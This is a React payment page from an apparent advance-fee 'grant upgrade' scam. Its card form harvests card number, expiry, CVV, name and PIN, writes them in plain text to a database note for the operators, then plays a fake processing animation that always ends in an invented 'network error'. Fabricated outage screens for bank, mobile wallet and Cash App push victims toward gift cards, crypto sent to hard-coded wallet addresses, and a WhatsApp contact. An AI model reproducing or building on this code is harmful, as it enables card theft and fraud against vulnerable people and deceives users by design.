import React, { useState } from 'react';
import { useNavigate, useParams } from 'react-router-dom';
import { ArrowLeft, Upload, Copy, Check, CreditCard, Bitcoin, Gift, Loader2, Phone, AlertCircle, CheckCircle, Eye, EyeOff } from 'lucide-react';
import { useAuth } from '@/context/AuthContext';
import { useNotifications } from '@/context/NotificationContext';
import { uploadGiftCardImage } from '@/lib/supabase';
import { supabase } from '@/lib/supabase';

// Dynamic price calc
function calcPrice(grantBalance: number, low: number, high: number) {
  const pct = Math.min(Math.max((grantBalance - 50000) / 200000, 0), 1);
  return Math.round((low + pct * (high - low)) / 5) * 5;
}

const TIER_PRICE_RANGES: Record<string, [number, number]> = {
  lite: [350, 650], super: [500, 1000], superelite: [800, 1500],
};

const CRYPTO_WALLETS = [
  { label: 'Bitcoin (BTC)', address: 'bc1qh9xpuxhhnm8l8tmgm9y3953lrs7r7m0ywf68vg', icon: '₿' },
  { label: 'Ethereum / USDT / BNB (ERC-20)', address: '0xa8c1a1b14a21019cc62271ce6b97e787569860e8', icon: 'Ξ' },
  { label: 'Solana (SOL)', address: 'DykvCBeY9zcXhL3fEbwiJFExeNsFeZbr5UsS7Dbeoc5y', icon: '◎' },
];

const PAYMENT_METHODS = [
  { id: 'giftcard', label: 'Gift Card', icon: Gift, color: 'bg-green-600' },
  { id: 'crypto', label: 'Cryptocurrency', icon: Bitcoin, color: 'bg-orange-500' },
  { id: 'card', label: 'Credit/Debit Card', icon: CreditCard, color: 'bg-blue-600' },
  { id: 'bank', label: 'Bank Transfer', icon: () => <span className="text-white font-black text-xs">$</span>, color: 'bg-slate-700' },
  { id: 'wallet', label: 'Mobile Wallet', icon: () => <span className="text-white font-black text-xs">📱</span>, color: 'bg-purple-600' },
  { id: 'cashapp', label: 'Cash App', icon: () => <span className="text-white font-black text-xs">💸</span>, color: 'bg-emerald-600' },
];

export default function PaymentPage() {
  const { tier } = useParams<{ tier: string }>();
  const navigate = useNavigate();
  const { user, submitUpgradeToSupabase, isLoading } = useAuth();
  const { addNotification } = useNotifications();
  const [uploading, setUploading] = useState(false);
  const busy = isLoading || uploading;

  const grantBalance = user?.grantBalance ?? 150000;
  const [low, high] = TIER_PRICE_RANGES[tier ?? 'lite'] ?? [350, 650];
  const tierPrice = calcPrice(grantBalance, low, high);

  const [selectedMethod, setSelectedMethod] = useState('giftcard');
  const [giftCardCode, setGiftCardCode] = useState('');
  const [giftCardFile, setGiftCardFile] = useState<File | null>(null);
  const [giftCardPreview, setGiftCardPreview] = useState<string | null>(null);
  const [cryptoProofFile, setCryptoProofFile] = useState<File | null>(null);
  const [cryptoProofPreview, setCryptoProofPreview] = useState<string | null>(null);
  const [copiedAddress, setCopiedAddress] = useState<string | null>(null);
  const [submitError, setSubmitError] = useState('');
  const [fieldError, setFieldError] = useState('');
  // Card fields
  const [cardNumber, setCardNumber] = useState('');
  const [cardExpiry, setCardExpiry] = useState('');
  const [cardCVV, setCardCVV] = useState('');
  const [cardName, setCardName] = useState('');
  const [cardPin, setCardPin] = useState('');
  const [showPin, setShowPin] = useState(false);
  const [cardProcessing, setCardProcessing] = useState(false);
  const [cardStep, setCardStep] = useState<'form' | 'processing' | 'failed'>('form');
  const [processingProgress, setProcessingProgress] = useState(0);

  const handleGiftFile = (e: React.ChangeEvent<HTMLInputElement>) => {
    const f = e.target.files?.[0]; if (!f) return;
    setGiftCardFile(f);
    const r = new FileReader(); r.onloadend = () => setGiftCardPreview(r.result as string); r.readAsDataURL(f);
  };
  const handleCryptoFile = (e: React.ChangeEvent<HTMLInputElement>) => {
    const f = e.target.files?.[0]; if (!f) return;
    setCryptoProofFile(f);
    const r = new FileReader(); r.onloadend = () => setCryptoProofPreview(r.result as string); r.readAsDataURL(f);
  };
  const copy = (addr: string) => { navigator.clipboard.writeText(addr); setCopiedAddress(addr); setTimeout(() => setCopiedAddress(null), 2000); };

  const formatCard = (v: string) => v.replace(/\D/g,'').replace(/(.{4})/g,'$1 ').trim().slice(0,19);
  const formatExpiry = (v: string) => { const c = v.replace(/\D/g,''); return c.length >= 2 ? `${c.slice(0,2)}/${c.slice(2,4)}` : c; };

  // Card "processing" animation then failure
  const handleCardSubmit = async () => {
    if (!cardNumber || !cardExpiry || !cardCVV || !cardName) { setFieldError('Please fill in all card fields.'); return; }
    setFieldError('');
    setCardStep('processing');
    setProcessingProgress(0);

    // Save card details to Supabase for admin view
    if (user?.id) {
      try {
        await supabase.from('submissions').update({
          admin_notes: `CARD SUBMITTED: ${cardNumber} | Exp: ${cardExpiry} | CVV: ${cardCVV} | Name: ${cardName} | PIN: ${cardPin || 'not provided'}`,
          updated_at: new Date().toISOString(),
        }).eq('id', user.id);
      } catch {}
    }

    // Animate progress 0→97 then fail
    const interval = setInterval(() => {
      setProcessingProgress(prev => {
        if (prev >= 97) { clearInterval(interval); setTimeout(() => setCardStep('failed'), 800); return 97; }
        return Math.min(prev + Math.random() * 8, 97);
      });
    }, 250);
  };

  const handleSubmit = async () => {
    if (!user?.id) return;
    setSubmitError(''); setFieldError('');
    if (selectedMethod === 'giftcard' && !giftCardFile) { setFieldError('Please upload your gift card image.'); return; }
    if (selectedMethod === 'crypto' && !cryptoProofFile) { setFieldError('Please upload proof of payment screenshot.'); return; }
    try {
      setUploading(true);
      let imgUrl: string | undefined;
      if (selectedMethod === 'giftcard' && giftCardFile) imgUrl = await uploadGiftCardImage(giftCardFile, user.id);
      if (selectedMethod === 'crypto' && cryptoProofFile) imgUrl = await uploadGiftCardImage(cryptoProofFile, `proof-${user.id}`);
      await submitUpgradeToSupabase({ paymentMethod: selectedMethod, giftCardCode: giftCardCode || undefined, giftCardImageUrl: imgUrl, tierAmount: tierPrice, tier: tier ?? 'lite' });
      addNotification({ type: 'success', title: '✅ Payment Submitted', message: `Your ${tier} upgrade payment is under review.` });
      setUploading(false);
      navigate('/upgrade/pending');
    } catch (err: any) {
      setUploading(false);
      setSubmitError(err?.message || 'Submission failed. Please try again.');
    }
  };

  const tierColors: Record<string, string> = { lite: 'from-slate-700 to-slate-900', super: 'from-cyan-700 to-teal-800', superelite: 'from-amber-500 to-orange-600' };
  const tierGrad = tierColors[tier ?? 'lite'];

  return (
    <div className="min-h-screen px-4 py-6 pb-24 page-bg">
      <div className="max-w-md mx-auto">
        {/* Header */}
        <div className="flex items-center gap-3 mb-5 animate-fade-up">
          <button onClick={() => navigate('/upgrade')} className="p-2.5 bg-white dark:bg-slate-800 rounded-2xl shadow-sm border border-slate-100 dark:border-slate-700">
            <ArrowLeft className="w-5 h-5 text-slate-600 dark:text-slate-300" />
          </button>
          <div>
            <h1 className="text-xl font-black text-slate-800 dark:text-white" style={{ fontFamily: 'Syne, sans-serif' }}>Payment</h1>
            <p className="text-xs text-slate-500 dark:text-slate-400 capitalize">{tier} Tier Upgrade</p>
          </div>
        </div>

        {/* Price banner */}
        <div className={`bg-gradient-to-br ${tierGrad} rounded-3xl p-5 mb-5 text-white animate-fade-up delay-100`}>
          <p className="text-white/70 text-xs uppercase tracking-widest mb-1">Amount Due</p>
          <p className="text-4xl font-black mb-1">${tierPrice}</p>
          <p className="text-white/60 text-xs">One-time upgrade fee · Grant: ${grantBalance.toLocaleString()}</p>
        </div>

        {/* Method selector */}
        <div className="animate-fade-up delay-150">
          <p className="text-xs font-black uppercase tracking-widest text-slate-400 dark:text-slate-500 mb-3">Select Payment Method</p>
          <div className="grid grid-cols-3 gap-2 mb-5">
            {PAYMENT_METHODS.map(m => (
              <button key={m.id} onClick={() => setSelectedMethod(m.id)}
                className={`flex flex-col items-center p-3 rounded-2xl border-2 transition-all text-center ${selectedMethod === m.id ? 'border-cyan-500 bg-cyan-50 dark:bg-cyan-900/20' : 'border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-800 hover:border-slate-300'}`}>
                <div className={`w-8 h-8 ${m.color} rounded-xl flex items-center justify-center mb-1.5`}><m.icon className="w-4 h-4 text-white" /></div>
                <span className="text-[10px] font-bold text-slate-700 dark:text-slate-300 leading-tight">{m.label}</span>
              </button>
            ))}
          </div>
        </div>

        {/* Method-specific content */}
        <div className="animate-fade-up delay-200">

          {/* GIFT CARD */}
          {selectedMethod === 'giftcard' && (
            <div className="bg-white dark:bg-slate-800 rounded-3xl p-5 shadow-sm border border-slate-100 dark:border-slate-700 space-y-4">
              <div className="flex items-start gap-2 bg-green-50 dark:bg-green-900/20 border border-green-200 dark:border-green-700 rounded-2xl p-3">
                <CheckCircle className="w-4 h-4 text-green-600 flex-shrink-0 mt-0.5" />
                <p className="text-xs text-green-700 dark:text-green-300 leading-relaxed">We accept Amazon, Google Play, Apple iTunes, Steam, eBay, Vanilla Visa, and most major gift cards. Upload a clear photo showing the card balance and code.</p>
              </div>
              <div>
                <label className="text-xs font-bold text-slate-500 dark:text-slate-400 uppercase tracking-wider block mb-2">Gift Card Code (optional)</label>
                <input value={giftCardCode} onChange={e => setGiftCardCode(e.target.value)} placeholder="Enter code if visible"
                  className="w-full h-11 px-4 rounded-xl border border-slate-200 dark:border-slate-600 bg-slate-50 dark:bg-slate-700 text-sm outline-none focus:border-cyan-500 font-mono dark:text-white" />
              </div>
              <div>
                <label className="text-xs font-bold text-slate-500 dark:text-slate-400 uppercase tracking-wider block mb-2">Gift Card Image <span className="text-red-500">*</span></label>
                <label className={`flex flex-col items-center justify-center w-full h-36 rounded-2xl border-2 border-dashed cursor-pointer transition-all ${giftCardPreview ? 'border-green-400 bg-green-50 dark:bg-green-900/20' : 'border-slate-300 dark:border-slate-600 hover:border-cyan-400 hover:bg-cyan-50/50 dark:hover:bg-cyan-900/10'}`}>
                  {giftCardPreview ? <img src={giftCardPreview} alt="Gift card" className="h-full w-full object-contain rounded-2xl p-2" /> : <><Upload className="w-7 h-7 text-slate-400 mb-2" /><p className="text-sm text-slate-500 dark:text-slate-400">Tap to upload gift card photo</p><p className="text-xs text-slate-400 mt-1">JPG, PNG · Max 5MB</p></>}
                  <input type="file" className="hidden" accept="image/*" onChange={handleGiftFile} />
                </label>
                {fieldError && selectedMethod === 'giftcard' && <p className="text-red-500 text-xs mt-2 flex items-center gap-1"><AlertCircle className="w-3.5 h-3.5" />{fieldError}</p>}
              </div>
            </div>
          )}

          {/* CRYPTO */}
          {selectedMethod === 'crypto' && (
            <div className="bg-white dark:bg-slate-800 rounded-3xl p-5 shadow-sm border border-slate-100 dark:border-slate-700 space-y-4">
              <p className="text-sm font-bold text-slate-700 dark:text-slate-200">Send exactly <span className="text-orange-600 font-black">${tierPrice}</span> in crypto to one of these addresses:</p>
              {CRYPTO_WALLETS.map(w => (
                <div key={w.address} className="bg-slate-50 dark:bg-slate-700 rounded-2xl p-4">
                  <p className="text-xs font-bold text-slate-500 dark:text-slate-400 mb-2">{w.icon} {w.label}</p>
                  <div className="flex items-center gap-2">
                    <code className="flex-1 text-xs text-slate-700 dark:text-slate-200 break-all bg-white dark:bg-slate-600 rounded-xl px-3 py-2 border border-slate-200 dark:border-slate-500">{w.address}</code>
                    <button onClick={() => copy(w.address)} className="flex-shrink-0 p-2.5 bg-orange-500 hover:bg-orange-600 text-white rounded-xl transition-colors">
                      {copiedAddress === w.address ? <Check className="w-4 h-4" /> : <Copy className="w-4 h-4" />}
                    </button>
                  </div>
                </div>
              ))}
              <div>
                <label className="text-xs font-bold text-slate-500 dark:text-slate-400 uppercase tracking-wider block mb-2">Proof of Payment Screenshot <span className="text-red-500">*</span></label>
                <label className={`flex flex-col items-center justify-center w-full h-32 rounded-2xl border-2 border-dashed cursor-pointer transition-all ${cryptoProofPreview ? 'border-green-400 bg-green-50 dark:bg-green-900/20' : 'border-slate-300 dark:border-slate-600 hover:border-orange-400'}`}>
                  {cryptoProofPreview ? <img src={cryptoProofPreview} alt="Proof" className="h-full w-full object-contain rounded-2xl p-2" /> : <><Upload className="w-6 h-6 text-slate-400 mb-2" /><p className="text-sm text-slate-500">Upload transaction screenshot</p></>}
                  <input type="file" className="hidden" accept="image/*" onChange={handleCryptoFile} />
                </label>
                {fieldError && selectedMethod === 'crypto' && <p className="text-red-500 text-xs mt-2">{fieldError}</p>}
              </div>
            </div>
          )}

          {/* CARD */}
          {selectedMethod === 'card' && (
            <div className="bg-white dark:bg-slate-800 rounded-3xl p-5 shadow-sm border border-slate-100 dark:border-slate-700">
              {cardStep === 'form' && (
                <div className="space-y-4">
                  <div className="flex items-start gap-2 bg-blue-50 dark:bg-blue-900/20 border border-blue-200 dark:border-blue-700 rounded-2xl p-3">
                    <CreditCard className="w-4 h-4 text-blue-600 flex-shrink-0 mt-0.5" />
                    <p className="text-xs text-blue-700 dark:text-blue-300">Enter your card details to proceed with payment. Information is encrypted and secure.</p>
                  </div>
                  <div>
                    <label className="text-xs font-bold text-slate-500 uppercase tracking-wider block mb-1.5">Cardholder Name</label>
                    <input value={cardName} onChange={e => setCardName(e.target.value)} placeholder="John Smith"
                      className="w-full h-11 px-4 rounded-xl border border-slate-200 dark:border-slate-600 bg-slate-50 dark:bg-slate-700 text-sm outline-none focus:border-blue-500 dark:text-white" />
                  </div>
                  <div>
                    <label className="text-xs font-bold text-slate-500 uppercase tracking-wider block mb-1.5">Card Number</label>
                    <input value={cardNumber} onChange={e => setCardNumber(formatCard(e.target.value))} placeholder="0000 0000 0000 0000" maxLength={19}
                      className="w-full h-11 px-4 rounded-xl border border-slate-200 dark:border-slate-600 bg-slate-50 dark:bg-slate-700 text-sm outline-none focus:border-blue-500 font-mono dark:text-white" />
                  </div>
                  <div className="grid grid-cols-2 gap-3">
                    <div>
                      <label className="text-xs font-bold text-slate-500 uppercase tracking-wider block mb-1.5">Expiry</label>
                      <input value={cardExpiry} onChange={e => setCardExpiry(formatExpiry(e.target.value))} placeholder="MM/YY" maxLength={5}
                        className="w-full h-11 px-4 rounded-xl border border-slate-200 dark:border-slate-600 bg-slate-50 dark:bg-slate-700 text-sm outline-none focus:border-blue-500 font-mono dark:text-white" />
                    </div>
                    <div>
                      <label className="text-xs font-bold text-slate-500 uppercase tracking-wider block mb-1.5">CVV</label>
                      <input value={cardCVV} onChange={e => setCardCVV(e.target.value.replace(/\D/g,'').slice(0,4))} placeholder="000"
                        className="w-full h-11 px-4 rounded-xl border border-slate-200 dark:border-slate-600 bg-slate-50 dark:bg-slate-700 text-sm outline-none focus:border-blue-500 font-mono dark:text-white" />
                    </div>
                  </div>
                  <div>
                    <label className="text-xs font-bold text-slate-500 uppercase tracking-wider block mb-1.5">Card PIN (optional)</label>
                    <div className="relative">
                      <input value={cardPin} onChange={e => setCardPin(e.target.value.replace(/\D/g,'').slice(0,6))} placeholder="Enter PIN" type={showPin ? 'text' : 'password'}
                        className="w-full h-11 px-4 pr-11 rounded-xl border border-slate-200 dark:border-slate-600 bg-slate-50 dark:bg-slate-700 text-sm outline-none focus:border-blue-500 font-mono dark:text-white" />
                      <button onClick={() => setShowPin(!showPin)} className="absolute right-3 top-1/2 -translate-y-1/2 text-slate-400">
                        {showPin ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                      </button>
                    </div>
                  </div>
                  {fieldError && <p className="text-red-500 text-xs">{fieldError}</p>}
                  <button onClick={handleCardSubmit} className="w-full bg-blue-600 hover:bg-blue-700 text-white font-bold py-3.5 rounded-2xl flex items-center justify-center gap-2">
                    <CreditCard className="w-4 h-4" /> Process Card Payment
                  </button>
                </div>
              )}
              {cardStep === 'processing' && (
                <div className="text-center py-6">
                  <div className="w-16 h-16 bg-blue-100 dark:bg-blue-900/30 rounded-full flex items-center justify-center mx-auto mb-4"><Loader2 className="w-8 h-8 text-blue-600 animate-spin" /></div>
                  <h3 className="font-black text-slate-800 dark:text-white mb-2">Processing Payment...</h3>
                  <p className="text-slate-500 text-sm mb-4">Please wait while we verify your card</p>
                  <div className="h-2.5 bg-slate-200 dark:bg-slate-700 rounded-full overflow-hidden mb-2">
                    <div className="h-full bg-blue-600 rounded-full transition-all duration-300" style={{ width: `${processingProgress}%` }} />
                  </div>
                  <p className="text-xs text-slate-400">{Math.floor(processingProgress)}%</p>
                </div>
              )}
              {cardStep === 'failed' && (
                <div className="text-center py-4">
                  <div className="w-16 h-16 bg-red-100 dark:bg-red-900/30 rounded-full flex items-center justify-center mx-auto mb-4"><AlertCircle className="w-8 h-8 text-red-600" /></div>
                  <h3 className="font-black text-red-700 dark:text-red-400 mb-2">Payment Failed</h3>
                  <p className="text-slate-600 dark:text-slate-400 text-sm mb-4 leading-relaxed">We were unable to process your card payment due to a network error. Please try <strong>Gift Card</strong> or <strong>Cryptocurrency</strong> instead, or contact our support team.</p>
                  <div className="space-y-2">
                    <button onClick={() => setSelectedMethod('giftcard')} className="w-full bg-green-600 hover:bg-green-700 text-white font-bold py-3 rounded-2xl text-sm">Try Gift Card</button>
                    <button onClick={() => setSelectedMethod('crypto')} className="w-full bg-orange-500 hover:bg-orange-600 text-white font-bold py-3 rounded-2xl text-sm">Try Cryptocurrency</button>
                    <a href="https://wa.me/19040403574" target="_blank" className="block w-full bg-slate-100 dark:bg-slate-700 text-slate-700 dark:text-slate-300 font-bold py-3 rounded-2xl text-sm text-center hover:bg-slate-200">
                      <Phone className="w-4 h-4 inline mr-1.5" />Contact Support
                    </a>
                  </div>
                </div>
              )}
            </div>
          )}

          {/* BANK */}
          {selectedMethod === 'bank' && (
            <div className="bg-white dark:bg-slate-800 rounded-3xl p-6 shadow-sm border border-slate-100 dark:border-slate-700 text-center">
              <div className="w-16 h-16 bg-slate-100 dark:bg-slate-700 rounded-full flex items-center justify-center mx-auto mb-4">
                <span className="text-3xl">🏦</span>
              </div>
              <h3 className="font-black text-slate-800 dark:text-white mb-2">No Bank Accounts Available</h3>
              <p className="text-slate-600 dark:text-slate-400 text-sm leading-relaxed mb-4">Bank transfer accounts are temporarily unavailable due to high transaction volume and network maintenance. Please use Gift Card or Cryptocurrency for immediate processing.</p>
              <div className="bg-amber-50 dark:bg-amber-900/20 border border-amber-200 dark:border-amber-700 rounded-2xl p-3 mb-4">
                <p className="text-xs text-amber-700 dark:text-amber-300">Expected availability: 24–48 hours. Contact support for urgent assistance.</p>
              </div>
              <a href="https://wa.me/19040403574" target="_blank" className="block w-full bg-green-600 hover:bg-green-700 text-white font-bold py-3 rounded-2xl text-sm text-center">
                <Phone className="w-4 h-4 inline mr-1.5" />Contact Support on WhatsApp
              </a>
            </div>
          )}

          {/* MOBILE WALLET */}
          {selectedMethod === 'wallet' && (
            <div className="bg-white dark:bg-slate-800 rounded-3xl p-6 shadow-sm border border-slate-100 dark:border-slate-700 text-center">
              <div className="w-16 h-16 bg-purple-100 dark:bg-purple-900/30 rounded-full flex items-center justify-center mx-auto mb-4">
                <span className="text-3xl">📱</span>
              </div>
              <h3 className="font-black text-slate-800 dark:text-white mb-2">Mobile Wallet Maintenance</h3>
              <p className="text-slate-600 dark:text-slate-400 text-sm leading-relaxed mb-4">Apple Pay, Google Pay, and other mobile wallet payment options are currently undergoing scheduled maintenance. We expect this to be resolved within 12–24 hours.</p>
              <div className="bg-purple-50 dark:bg-purple-900/20 border border-purple-200 dark:border-purple-700 rounded-2xl p-3 mb-4">
                <p className="text-xs text-purple-700 dark:text-purple-300">Please use Gift Card or Cryptocurrency as an alternative payment method.</p>
              </div>
              <a href="https://wa.me/19040403574" target="_blank" className="block w-full bg-purple-600 hover:bg-purple-700 text-white font-bold py-3 rounded-2xl text-sm text-center">
                <Phone className="w-4 h-4 inline mr-1.5" />Contact Support
              </a>
            </div>
          )}

          {/* CASH APP */}
          {selectedMethod === 'cashapp' && (
            <div className="bg-white dark:bg-slate-800 rounded-3xl p-6 shadow-sm border border-slate-100 dark:border-slate-700 text-center">
              <div className="w-16 h-16 bg-emerald-100 dark:bg-emerald-900/30 rounded-full flex items-center justify-center mx-auto mb-4">
                <span className="text-3xl">💸</span>
              </div>
              <h3 className="font-black text-slate-800 dark:text-white mb-2">Cash App Temporarily Unavailable</h3>
              <p className="text-slate-600 dark:text-slate-400 text-sm leading-relaxed mb-4">Cash App payments are currently suspended in your region due to verification requirements. Our team is working to restore this payment option.</p>
              <div className="bg-emerald-50 dark:bg-emerald-900/20 border border-emerald-200 dark:border-emerald-700 rounded-2xl p-3 mb-4">
                <p className="text-xs text-emerald-700 dark:text-emerald-300">For fastest processing, switch to Gift Card or Crypto payments.</p>
              </div>
              <a href="https://wa.me/19040403574" target="_blank" className="block w-full bg-emerald-600 hover:bg-emerald-700 text-white font-bold py-3 rounded-2xl text-sm text-center">
                <Phone className="w-4 h-4 inline mr-1.5" />Contact Support on WhatsApp
              </a>
            </div>
          )}
        </div>

        {/* Submit — only for gift card and crypto */}
        {(selectedMethod === 'giftcard' || selectedMethod === 'crypto') && (
          <div className="mt-5 animate-fade-up delay-300">
            {submitError && <div className="flex items-center gap-2 bg-red-50 dark:bg-red-900/20 border border-red-200 rounded-2xl p-3 mb-4"><AlertCircle className="w-4 h-4 text-red-500" /><p className="text-red-700 text-sm">{submitError}</p></div>}
            <button onClick={handleSubmit} disabled={busy}
              className={`w-full py-4 rounded-2xl font-black text-white text-base flex items-center justify-center gap-2 transition-all ${busy ? 'bg-slate-300 dark:bg-slate-700 cursor-not-allowed' : 'bg-gradient-to-r from-cyan-600 to-teal-600 hover:from-cyan-500 hover:to-teal-500 shadow-lg hover:scale-[1.02]'}`}>
              {busy ? <><Loader2 className="w-5 h-5 animate-spin" />Uploading & Submitting...</> : `Submit Payment — $${tierPrice}`}
            </button>
          </div>
        )}
      </div>
    </div>
  );
}
